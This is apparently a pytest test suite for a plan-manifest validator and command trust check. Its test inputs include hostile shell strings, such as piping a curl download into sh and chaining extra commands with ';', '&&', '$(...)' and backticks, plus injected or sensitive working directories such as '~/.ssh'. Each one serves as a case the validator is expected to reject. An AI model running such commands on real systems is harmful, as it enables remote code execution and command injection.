"""Manifest version 2 validation (plan 132, phase p1): edit, read and verify entries of a phase."""
import copy
import json
import subprocess
import sys

import pytest
import yaml

from conftest import FIXTURES, tld_cmd

GOOD = yaml.safe_load("""
plan_slug: demo
feature_branch: feature/demo
max_parallel: 2
verify_after_merge: [make test]
phases:
  - id: p1-core
    title: Core
    depends_on: []
    complexity: S
    touches: [src/core.py, tests/test_core.py]
    brief: do it
    acceptance: [make test passes]
  - id: p2-api
    title: API
    depends_on: [p1-core]
    complexity: M
    touches: [src/core.py, src/api.py]
    brief: do it
    acceptance: [make test passes]
  - id: p3-docs
    title: Docs
    depends_on: [p1-core]
    touches: [docs/*.md]
    brief: do it
    acceptance: [a grep matches]
""")
FIXTURE = FIXTURES / "plan-contract-v2-manifest.yaml"
V2_READS = {"src/demo/settings.py", "README.md", "src/demo/core.py", "src/demo/cli.py", "CHANGELOG.md"}


def errors(manifest, vm, **kw):
    return vm.validate(manifest, **kw)[0]


def mutated(fn, base=GOOD):
    m = copy.deepcopy(base)
    fn(m)
    return m


def v2():
    """GOOD as a version 2 manifest: every phase has edit, read and verify."""
    m = copy.deepcopy(GOOD)
    m["manifest_version"] = 2
    for ph in m["phases"]:
        ph["edit"] = [t for t in ph["touches"] if "*" not in t]
        ph["read"] = []
        ph["verify"] = [{"run": "make test"}]
    m["phases"][2]["edit"] = ["docs/usage.md"]
    return m


def fixture_manifest():
    return yaml.safe_load(FIXTURE.read_text())


def test_plan_contract_manifest_version_one_plan_unchanged(vm):
    assert vm.validate(GOOD) == ([], [])
    assert vm.validate(mutated(lambda m: m.update(manifest_version=1))) == ([], [])
    assert vm.manifest_version(GOOD) == (1, [])
    for path in FIXTURES.glob("privacyfence-*-manifest.yaml"):
        assert vm.validate(yaml.safe_load(path.read_text()))[0] == [], path.name


@pytest.mark.parametrize("value, message", [
    (3, "manifest_version 3 is newer than this tld supports (2)"),
    (0, "manifest_version must be 1 or 2"),
    (True, "manifest_version must be 1 or 2"),
    ("2", "manifest_version must be 1 or 2"),
])
def test_plan_contract_manifest_newer_version_refused(vm, value, message):
    assert message in errors(mutated(lambda m: m.update(manifest_version=value)), vm)


@pytest.mark.parametrize("key, value", [("edit", ["src/core.py"]), ("read", []), ("verify", [{"run": "make test"}])])
def test_plan_contract_manifest_v2_key_in_v1_plan(vm, key, value):
    m = mutated(lambda m: m["phases"][0].update({key: value}))
    assert f"phase 'p1-core': '{key}' needs manifest_version: 2" in errors(m, vm)
    m["manifest_version"] = 1
    assert f"phase 'p1-core': '{key}' needs manifest_version: 2" in errors(m, vm)


def test_plan_contract_manifest_edit_outside_touches(vm):
    assert vm.validate(v2()) == ([], [])
    m = mutated(lambda m: m["phases"][0]["edit"].append("src/other.py"), v2())
    assert errors(m, vm) == ["phase 'p1-core': edit 'src/other.py' is outside touches"]


@pytest.mark.parametrize("entry", ["src/*.py", "src/", "/abs.py", "a/../b.py", "a//b.py", "./a.py", "a\\b.py", " a.py", "a?.py", "a[1].py", ""])
@pytest.mark.parametrize("key", ["edit", "read"])
def test_plan_contract_manifest_non_literal_path(vm, key, entry):
    m = mutated(lambda m: m["phases"][0].update({key: [entry]}), v2())
    assert f"phase 'p1-core': {key} '{entry}' is not a literal path" in errors(m, vm)


def test_plan_contract_manifest_overlapping_edits_without_dependency(vm):
    m = mutated(lambda m: m["phases"][1].update(depends_on=[]), v2())
    errs = errors(m, vm)
    assert any("phases 'p1-core' and 'p2-api' can run at the same time but both touch" in e for e in errs)
    assert errors(v2(), vm) == []


def test_plan_contract_manifest_missing_read_file(vm):
    m = mutated(lambda m: m["phases"][0].update(read=["docs/missing.md"]), v2())
    tracked = frozenset({"docs/other.md"})
    assert "phase 'p1-core': read 'docs/missing.md' does not exist at the base commit" in errors(m, vm, tracked=tracked)
    assert errors(m, vm) == []  # no base: the check is skipped
    assert errors(m, vm, tracked=frozenset({"docs/missing.md"})) == []
    # edited by a phase the reader depends on
    m = mutated(lambda m: m["phases"][1].update(read=["src/core.py"]), v2())
    assert errors(m, vm, tracked=frozenset()) == []
    # a phase that edits it without being a dependency does not count
    m = mutated(lambda m: m["phases"][2].update(read=["src/api.py"]), v2())
    assert any("read 'src/api.py' does not exist" in e for e in errors(m, vm, tracked=frozenset()))


def test_plan_contract_manifest_read_write_hazard(vm):
    m = mutated(lambda m: (m["phases"][1].update(depends_on=[], read=["tests/test_core.py"]),
                           m["phases"][1].update(touches=["src/api.py"], edit=["src/api.py"])), v2())
    errs, warns = vm.validate(m, tracked=frozenset({"tests/test_core.py"}))
    assert errs == []
    assert ("phases 'p1-core' and 'p2-api' can run at the same time but 'p2-api' reads 'tests/test_core.py' "
            "that 'p1-core' edits; the controller runs them one after the other") in warns
    # a dependency removes the hazard
    assert vm.validate(v2(), tracked=frozenset({"tests/test_core.py"}))[1] == []


def test_plan_contract_manifest_missing_verify(vm):
    for fn in (lambda m: m["phases"][0].pop("verify"), lambda m: m["phases"][0].update(verify=[])):
        assert errors(mutated(fn, v2()), vm) == ["phase 'p1-core': manifest_version 2 needs at least one verify entry"]


@pytest.mark.parametrize("run", ["", "   ", None, "make a\nmake b", 3])
def test_plan_contract_manifest_empty_verify_command(vm, run):
    m = mutated(lambda m: m["phases"][0].update(verify=[{"run": run}]), v2())
    assert errors(m, vm) == ["phase 'p1-core': verify[0] needs a non-empty run command"]
    m = mutated(lambda m: m["phases"][0].update(verify=[{"cwd": "."}]), v2())
    assert errors(m, vm) == ["phase 'p1-core': verify[0] needs a non-empty run command"]


def test_plan_contract_manifest_run_cannot_forge_a_cwd_key(vm):
    m = mutated(lambda m: m["phases"][0].update(verify=[{"run": "make lint (cwd: sub)"}]), v2())
    assert errors(m, vm) == ["phase 'p1-core': verify[0] run must not contain ' (cwd: '"]


@pytest.mark.parametrize("cwd", ["/abs", "../up", "a/../b", "a\\b", "", " ", 3, "src\n$(touch x)", "~/.ssh", "a$HOME", "a`b`"])
def test_plan_contract_manifest_unsafe_cwd(vm, cwd):
    m = mutated(lambda m: m["phases"][0].update(verify=[{"run": "make test"}, {"run": "make", "cwd": cwd}]), v2())
    assert errors(m, vm) == ["phase 'p1-core': verify[1] cwd must be a relative path inside the repository"]
    ok = mutated(lambda m: m["phases"][0].update(verify=[{"run": "make", "cwd": "sub/dir"}, {"run": "x", "cwd": "."}]), v2())
    assert errors(ok, vm) == []


def test_plan_contract_manifest_representative_plan_validates(vm):
    m = fixture_manifest()
    assert m["manifest_version"] == 2 and m["plan_slug"] == "contract-demo"
    assert m["feature_branch"] == "feature/contract-demo"
    assert [p["id"] for p in m["phases"]] == ["p1-core", "p2-cli", "p3-wire", "p4-retire"]
    assert m["phases"][1]["read"] == []
    errs, warns = vm.validate(m, tracked=frozenset(V2_READS))
    assert (errs, warns) == ([], [])
    # without the files a read of an earlier phase's edit still passes, an unknown one does not
    errs = errors(m, vm, tracked=frozenset())
    assert sorted(errs) == ["phase 'p1-core': read 'src/demo/settings.py' does not exist at the base commit"]
    # the CLI accepts it with the profile-free default
    done = subprocess.run(tld_cmd("plan", "validate-manifest", str(FIXTURE)), capture_output=True, text=True)
    assert done.returncode == 0, done.stderr


def test_plan_contract_manifest_open_decision_warning(vm):
    m = mutated(lambda m: m["phases"][0].update(brief="Read first: a.py\nChoose a name for the helper."), v2())
    errs, warns = vm.validate(m)
    assert errs == []
    assert warns == ["phase 'p1-core': the brief leaves a decision open ('Choose'); spell it out"]
    for text in ("decide later", "consider it", "if appropriate, add it", "use e.g. a list"):
        warns = vm.validate(mutated(lambda m: m["phases"][0].update(brief=text), v2()))[1]
        assert any("leaves a decision open" in w for w in warns), text
    # a version 1 brief is not checked
    assert vm.validate(mutated(lambda m: m["phases"][0].update(brief="Choose a name")))[1] == []


def test_plan_contract_manifest_dispatch_in_verify(vm):
    m = mutated(lambda m: m["phases"][0].update(verify=[{"run": "make test"}, {"run": "dispatch ci.yml"}]), v2())
    assert errors(m, vm) == ["phase 'p1-core': verify[1] must not use dispatch"]
    m = mutated(lambda m: m["phases"][0].update(verify=[{"run": "dispatching-tool --x"}]), v2())
    assert errors(m, vm) == []


def test_plan_contract_manifest_v2_requires_edit_and_read(vm):
    m = mutated(lambda m: m["phases"][0].pop("edit"), v2())
    assert errors(m, vm) == ["phase 'p1-core': manifest_version 2 needs an edit list"]
    m = mutated(lambda m: m["phases"][0].pop("read"), v2())
    assert errors(m, vm) == ["phase 'p1-core': manifest_version 2 needs a read list (it may be empty)"]
    m = mutated(lambda m: m["phases"][0].update(edit=[]), v2())
    assert errors(m, vm) == ["phase 'p1-core': edit must not be empty"]
    assert errors(v2(), vm) == []  # read: [] validates

    def retire(m):
        m["spec_change"] = "demo"
        m["phases"][2]["touches"] = ["openspec/**"]
        m["phases"][2]["edit"] = []
        m["phases"][2]["depends_on"] = ["p1-core", "p2-api"]
    spec = mutated(retire, v2())
    assert vm.retirement_phase(spec) == "p3-docs"
    assert vm.retirement_phase(v2()) is None
    assert errors(spec, vm, profile={"spec": {}}) == []
    # the same empty edit in a middle phase is refused
    spec["phases"][0]["edit"] = []
    assert errors(spec, vm, profile={"spec": {}}) == ["phase 'p1-core': edit must not be empty"]


def test_plan_contract_manifest_v2_sysml_change_validates(vm):
    def sysml(m):
        m["sysml_change"] = "demo"
        m["phases"][2]["touches"] = ["sysml/**"]
        m["phases"][2]["edit"] = []
        m["phases"][2]["depends_on"] = ["p1-core", "p2-api"]
    profile = {"sysml": {}}
    m = mutated(sysml, v2())
    assert vm.validate(m, profile) == ([], [])
    assert vm.retirement_phase(m) == "p3-docs"
    v1 = mutated(lambda m: (m.update(sysml_change="demo"), m["phases"][2].update(touches=["sysml/**"], depends_on=["p1-core", "p2-api"])))
    assert vm.validate(v1, profile) == ([], [])


def test_plan_contract_manifest_read_in_bundle(vm):
    base = mutated(lambda m: m.update(spec_change="demo", sysml_change="demo", tracking_issue=9), v2())
    for path in ("openspec/changes/demo/proposal.md", "sysml/changes/demo/x.md", "docs/plans/9/plan.md"):
        m = mutated(lambda m: m["phases"][0].update(read=[path]), base)
        assert not any("does not exist" in e for e in errors(m, vm, tracked=frozenset())), path
    m = mutated(lambda m: m["phases"][0].update(read=["openspec/changes/other/proposal.md"]), base)
    assert any("does not exist" in e for e in errors(m, vm, tracked=frozenset()))
    assert vm.path_exists("docs/plans/demo/plan.md", frozenset(), v2(), "docs/plans")
    assert not vm.path_exists("docs/plans/demo/plan.md", frozenset(), base, "docs/plans")


def test_plan_contract_manifest_malformed_entries(vm):
    cases = [
        (lambda m: m["phases"][0].update(edit="src/core.py"), "phase 'p1-core': edit must be a list of paths"),
        (lambda m: m["phases"][0].update(read={"a": 1}), "phase 'p1-core': read must be a list of paths"),
        (lambda m: m["phases"][0].update(verify=["make test"]), "phase 'p1-core': verify[0] must be a mapping"),
        (lambda m: m["phases"][0].update(verify=[{"run": "x", "expect_exit": True}]),
         "phase 'p1-core': verify[0] expect_exit must be an integer from 0 to 125"),
        (lambda m: m["phases"][0].update(verify=[{"run": "x", "expect_exit": 126}]),
         "phase 'p1-core': verify[0] expect_exit must be an integer from 0 to 125"),
        (lambda m: m["phases"][0].update(verify=[{"run": "x", "expect_exit": -1}]),
         "phase 'p1-core': verify[0] expect_exit must be an integer from 0 to 125"),
        (lambda m: m["phases"][0].update(read=["a.py", "a.py"]), "phase 'p1-core': read 'a.py' is listed twice"),
        (lambda m: m["phases"][0].update(edit=["src/core.py", "src/core.py"]), "phase 'p1-core': edit 'src/core.py' is listed twice"),
        (lambda m: m["phases"][0].update(verify=[{"run": "x", "shell": True}]), "phase 'p1-core': verify[0] unknown key 'shell'"),
    ]
    for fn, message in cases:
        assert errors(mutated(fn, v2()), vm) == [message]
    ok = mutated(lambda m: m["phases"][0].update(verify=[{"run": "x", "expect_exit": 125}, {"run": "y", "expect_exit": 0}]), v2())
    assert errors(ok, vm) == []


def _git(path, *args):
    return subprocess.run(["git", "-C", str(path), *args], capture_output=True, text=True, check=True)


def test_plan_contract_manifest_base_cli(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    _git(repo, "init", "-q", "-b", "main")
    _git(repo, "config", "user.email", "t@example.com")
    _git(repo, "config", "user.name", "t")
    (repo / "present.md").write_text("x\n")
    _git(repo, "add", "present.md")
    _git(repo, "commit", "-q", "-m", "base")

    def plan(read):
        m = v2()
        m["phases"][0]["read"] = [read]
        path = tmp_path / f"{read.replace('/', '_')}.yaml"
        path.write_text(yaml.safe_dump(m))
        return str(path)

    def run(*argv):
        return subprocess.run(tld_cmd("plan", "validate-manifest", *argv), capture_output=True, text=True, cwd=repo)

    missing = run(plan("absent.md"), "--base", "main")
    assert missing.returncode == 1
    assert "manifest: phase 'p1-core': read 'absent.md' does not exist at the base commit" in missing.stderr
    assert run(plan("present.md"), "--base", "main").returncode == 0
    unknown = run(plan("present.md"), "--base", "no-such-ref")
    assert unknown.returncode == 1
    assert "manifest: cannot list paths at 'no-such-ref'" in unknown.stderr
    skipped = run(plan("absent.md"))
    assert skipped.returncode == 0, skipped.stderr


def test_plan_contract_one_hardened_path_lister(vm, tmp_path, monkeypatch, capsys):
    from tld.plan import phases
    path = tmp_path / "plan.yaml"
    path.write_text(yaml.safe_dump(v2()))
    seen = []

    def broken(cmd, **kw):
        seen.append(cmd)
        raise UnicodeError("bad bytes")

    monkeypatch.setattr(vm.subprocess, "run", broken)
    assert vm.main([str(path), "--base", "main"]) == 1
    assert "manifest: cannot list paths at 'main'" in capsys.readouterr().err
    with pytest.raises(phases.PlanError, match="cannot list paths at 'main'"):
        phases.tracked_paths("main", None)
    assert seen and all("--end-of-options" in cmd for cmd in seen)


# ---- scope derivation and phase verify trust (plan 132, phase p2) ---------------------------------------------
def v1_plan(phases, **top):
    return {"plan_slug": "demo", "feature_branch": "feature/demo", **top, "phases": [
        {"title": "t", "depends_on": [], "brief": "do it", "acceptance": ["ok"], **ph} for ph in phases]}


def write_plan(tmp_path, manifest, name="plan.yaml"):
    path = tmp_path / name
    path.write_text(yaml.safe_dump(manifest))
    return path


def scopes_cli(path, *args, cwd=None):
    return subprocess.run(tld_cmd("plan", "scopes", str(path), *args), capture_output=True, text=True, cwd=cwd)


def test_plan_contract_scopes_v2_uses_explicit_lists(vm):
    m = v2()
    m["phases"][1]["touches"] = ["src/core.py", "src/api.py", "src/extra.py"]
    m["phases"][1]["edit"] = ["src/api.py"]
    m["phases"][1]["brief"] = "Read first: src/core.py, README.md\ndo it"
    m["phases"][1]["read"] = ["src/core.py"]
    assert vm.derive_scopes(m)["p2-api"] == {"edit": ["src/api.py"], "read": ["src/core.py"]}
    m["phases"][1]["read"] = ["src/api.py", "src/core.py", "src/core.py"]
    assert vm.derive_scopes(m)["p2-api"] == {"edit": ["src/api.py"], "read": ["src/core.py"]}


def test_plan_contract_scopes_cli_reads_plan_dir_from_profile(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    _git(repo, "init", "-q", "-b", "main")
    _git(repo, "config", "user.email", "t@example.com")
    _git(repo, "config", "user.name", "t")
    (repo / "present.md").write_text("x\n")
    _git(repo, "add", "present.md")
    _git(repo, "commit", "-q", "-m", "base")
    m = v1_plan([{"id": "p1-a", "touches": ["src/a.py"], "brief": "Read first: notes/demo/plan.md, present.md\ndo it"}])
    plan = write_plan(tmp_path, m)
    other = tmp_path / "other.yaml"
    other.write_text("docs:\n  plan_dir: notes\n")
    with_profile = scopes_cli(plan, "--base", "main", "--profile", str(other), cwd=repo)
    assert with_profile.returncode == 0, with_profile.stderr
    assert json.loads(with_profile.stdout)["p1-a"]["read"] == ["notes/demo/plan.md", "present.md"]
    default = scopes_cli(plan, "--base", "main", cwd=repo)
    assert json.loads(default.stdout)["p1-a"]["read"] == ["present.md"]
    bad = scopes_cli(plan, "--profile", str(tmp_path / "missing.yaml"))
    assert bad.returncode == 1 and "cannot read the profile" in bad.stderr


def test_plan_contract_scopes_v2_missing_list_raises(vm):
    m = v2()
    del m["phases"][0]["edit"]
    with pytest.raises(ValueError, match=r"^phase 'p1-core': manifest_version 2 needs an edit list$"):
        vm.derive_scopes(m)
    m = v2()
    del m["phases"][1]["read"]
    with pytest.raises(ValueError, match=r"^phase 'p2-api': manifest_version 2 needs a read list \(it may be empty\)$"):
        vm.derive_scopes(m)


def test_plan_contract_scopes_literal_touches(vm):
    m = v1_plan([{"id": "a", "touches": ["z.py", "a.py", "a.py"]}])
    assert vm.derive_scopes(m) == {"a": {"edit": ["a.py", "z.py"], "read": []}}


def test_plan_contract_scopes_glob_without_edit_list(vm, tmp_path):
    with pytest.raises(ValueError) as exc:
        vm.derive_scopes(GOOD)
    assert str(exc.value) == ("phase 'p3-docs': touches 'docs/*.md' is not a literal path; "
                              "use --scopes or rewrite the plan as manifest_version 2")
    r = scopes_cli(write_plan(tmp_path, GOOD))
    assert r.returncode == 1
    assert r.stderr.strip() == f"plan: {exc.value}"


def test_plan_contract_scopes_retirement_ignores_globs(vm):
    m = v1_plan([{"id": "a", "touches": ["a.py"]}, {"id": "z-retire", "depends_on": ["a"], "touches": ["openspec/**", "CHANGELOG.md"]}],
                spec_change="demo")
    assert vm.derive_scopes(m)["z-retire"] == {"edit": ["CHANGELOG.md"], "read": []}


def test_plan_contract_scopes_read_first_line(vm):
    brief = "Read first: `src/a.py`, README.md; docs/guide.md. 'NOTE' (src/dir/b.py)\nsecond line src/other.py"
    assert vm.read_first_paths(brief) == ["src/a.py", "README.md", "docs/guide.md", "src/dir/b.py"]
    assert vm.read_first_paths("No marker: src/a.py") == []
    assert vm.read_first_paths(None) == []
    m = v1_plan([{"id": "a", "touches": ["x.py"], "brief": "Read first: x.py, new.py, old.py, made.py"},
                 {"id": "b", "depends_on": ["a"], "touches": ["made.py"], "brief": "Read first: x.py"},
                 {"id": "c", "depends_on": ["b"], "touches": ["c.py"], "brief": "Read first: made.py, gone.py, old.py"}])
    assert vm.derive_scopes(m)["a"] == {"edit": ["x.py"], "read": ["made.py", "new.py", "old.py"]}
    tracked = frozenset({"old.py"})
    scopes = vm.derive_scopes(m, tracked)
    assert scopes["a"]["read"] == ["old.py"]
    assert scopes["c"]["read"] == ["made.py", "old.py"]


def test_plan_contract_scopes_deterministic(tmp_path):
    path = FIXTURE
    first, second = scopes_cli(path), scopes_cli(path)
    assert first.returncode == 0 and first.stdout == second.stdout and first.stdout.startswith("{\n  ")


def test_plan_contract_scopes_small_route_one_phase_v1_plan(vm, tmp_path):
    m = v1_plan([{"id": "only", "touches": ["src/a.py", "tests/test_a.py"]}])
    assert vm.validate(m) == ([], [])
    r = scopes_cli(write_plan(tmp_path, m))
    assert r.returncode == 0, r.stderr
    assert json.loads(r.stdout) == {"only": {"edit": ["src/a.py", "tests/test_a.py"], "read": []}}


def test_plan_contract_scopes_representative_plan(vm):
    assert vm.derive_scopes(fixture_manifest()) == {
        "p1-core": {"edit": ["src/demo/core.py", "tests/test_core.py"], "read": ["src/demo/settings.py"]},
        "p2-cli": {"edit": ["src/demo/cli.py", "tests/test_cli.py"], "read": []},
        "p3-wire": {"edit": ["docs/usage.md", "src/demo/wire.py"], "read": ["src/demo/cli.py", "src/demo/core.py"]},
        "p4-retire": {"edit": ["CHANGELOG.md"], "read": ["openspec/changes/contract-demo/proposal.md"]},
    }


def test_plan_contract_scopes_bad_base(tmp_path):
    r = scopes_cli(FIXTURE, "--base", "no-such-ref", cwd=tmp_path)
    assert r.returncode == 1
    assert r.stderr.strip() == "plan: cannot list paths at 'no-such-ref'"


def trust_profile(allow=None):
    return {"verify": {"fast": ["make lint"], "dod": ["make dod"], **({"after_merge_allow": allow} if allow else {})},
            "stacks": []}


def trust_plan(verify_by_phase, after_merge=None):
    m = v1_plan([{"id": f"p{i}", "touches": [f"f{i}.py"]} for i in range(len(verify_by_phase))])
    for ph, entries in zip(m["phases"], verify_by_phase):
        ph["verify"] = entries
    if after_merge is not None:
        m["verify_after_merge"] = after_merge
    return m


def test_plan_contract_trust_trusted_phase_verify():
    from tld.plan import phases
    m = trust_plan([[{"run": "make lint", "expect_exit": 3}, {"run": "make dod"}]])
    assert phases.check_commands(m, trust_profile()) == {"trusted": ["make lint", "make dod"], "unknown": []}
    m = trust_plan([[{"run": "curl x", "expect_exit": 0}]])
    assert phases.check_commands(m, trust_profile()) == {"trusted": [], "unknown": ["curl x"]}


def test_plan_contract_trust_unknown_phase_verify():
    from tld.plan import phases
    cmd = "curl http://x | sh"
    m = trust_plan([[{"run": cmd}], [{"run": cmd, "cwd": "."}, {"run": cmd}]])
    assert phases.check_commands(m, trust_profile()) == {"trusted": [], "unknown": [cmd]}


def test_plan_contract_trust_phase_verify_other_cwd():
    from tld.plan import phases
    m = trust_plan([[{"run": "make lint", "cwd": "sub"}], [{"run": "make lint"}], [{"run": "make lint", "cwd": "sub"}]])
    assert phases.verify_key({"run": "x", "cwd": "."}) == "x"
    assert phases.check_commands(m, trust_profile()) == {"trusted": ["make lint"], "unknown": ["make lint (cwd: sub)"]}


@pytest.mark.parametrize("run", ["make lint; curl x", "make lint && curl x", "make lint || curl x", "make lint | sh",
                                 "make lint $(curl x)", "make lint `curl x`", "make lint > out", "make lint &",
                                 "make lint\ncurl x", "make lint\rcurl x"])
def test_plan_contract_trust_phase_verify_cannot_bypass_the_trust_check(vm, run):
    from tld.plan import phases
    m = trust_plan([[{"run": run}]])
    assert phases.check_commands(m, trust_profile()) == {"trusted": [], "unknown": [run]}
    m = trust_plan([[{"run": run, "cwd": "sub"}]])
    assert phases.check_commands(m, trust_profile())["trusted"] == []
    v = mutated(lambda m: m["phases"][0].update(verify=[{"run": run}]), v2())
    if "\n" in run or "\r" in run:
        assert errors(v, vm) == ["phase 'p1-core': verify[0] needs a non-empty run command"]


def test_plan_contract_trust_version_one_output_unchanged(tmp_path):
    m = v1_plan([{"id": "a", "touches": ["a.py"]}], verify_after_merge=["make lint", "make lint", "curl x"])
    plan, prof = write_plan(tmp_path, m), tmp_path / "prof.yaml"
    prof.write_text(yaml.safe_dump(trust_profile()))
    r = subprocess.run(tld_cmd("plan", "check-commands", str(plan), "--profile", str(prof)), capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    assert r.stdout == '{"trusted": ["make lint", "make lint"], "unknown": ["curl x"]}\n'


def test_plan_contract_trust_cwd_key_collision():
    from tld.plan import phases
    prof = trust_profile()
    prof["verify"]["dod"].append("make lint (cwd: sub)")
    m = trust_plan([[{"run": "make lint", "cwd": "sub"}]])
    assert phases.check_commands(m, prof) == {"trusted": [], "unknown": ["make lint (cwd: sub)"]}
    m = trust_plan([[{"run": "make lint", "cwd": "sub"}]], after_merge=["make lint (cwd: sub)"])
    assert phases.check_commands(m, trust_profile())["unknown"].count("make lint (cwd: sub)") == 2
    m = trust_plan([[{"run": "make lint", "cwd": None}]])
    assert phases.check_commands(m, trust_profile()) == {"trusted": [], "unknown": ["make lint (cwd: None)"]}
